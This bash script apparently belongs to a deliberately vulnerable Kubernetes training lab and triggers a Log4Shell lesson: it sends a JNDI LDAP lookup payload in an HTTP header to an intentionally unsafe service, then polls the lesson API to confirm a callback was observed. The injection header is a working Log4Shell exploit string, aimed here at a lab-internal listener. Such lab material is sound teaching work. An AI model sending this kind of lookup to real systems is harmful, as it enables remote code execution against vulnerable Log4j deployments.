#!/usr/bin/env bash
# Trigger the K01 Log4Shell lookup against the unsafe service and confirm the
# lesson listener observed the callback. No listener on your machine is needed:
# the lesson service itself runs the callback listener on port 1389.
#
# Usage: ACCESS_TOKEN=<app-user bearer token> bash scripts/local-lessons/trigger-k01.sh
# Optional: LESSONS_BASE_URL (default http://madgoat.tech/api/lessons)
set -euo pipefail

base="${LESSONS_BASE_URL:-http://madgoat.tech/api/lessons}"
if [[ -z "${ACCESS_TOKEN:-}" ]]; then
  echo "Set ACCESS_TOKEN to an app-user bearer token." >&2
  exit 1
fi

echo "1. Sending the Log4Shell lookup to the unsafe service..."
status=$(curl -sS -o /dev/null -w '%{http_code}' -m 30 \
  -H 'X-API-Version: ${jndi:ldap://lesson.default.svc.cluster.local:1389/k01}' \
  "http://madgoat.tech/api/goat4shell-unsafe/goatShell" || true)
echo "   unsafe service responded: HTTP ${status}"

echo "2. Checking the callback listener through Explore..."
for attempt in 1 2 3 4 5; do
  observed=$(curl -sS -m 20 -X POST "$base/kubernetes-lessons/labs/K01/explore" \
    -H "Authorization: Bearer $ACCESS_TOKEN" \
    -H 'Content-Type: application/json' \
    -d '{"action":"inspect-workload","target":"mad4shell-unsafe"}' \
    | python3 -c 'import sys,json; print(json.load(sys.stdin)["observations"].get("log4shellListener",{}).get("callbackObserved"))')
  if [[ "$observed" == "True" ]]; then
    echo "   callbackObserved = true (attempt $attempt)"
    exit 0
  fi
  sleep 2
done
echo "   callbackObserved = false. Check that the lesson Service exposes port 1389 and that the unsafe pod is running." >&2
exit 1
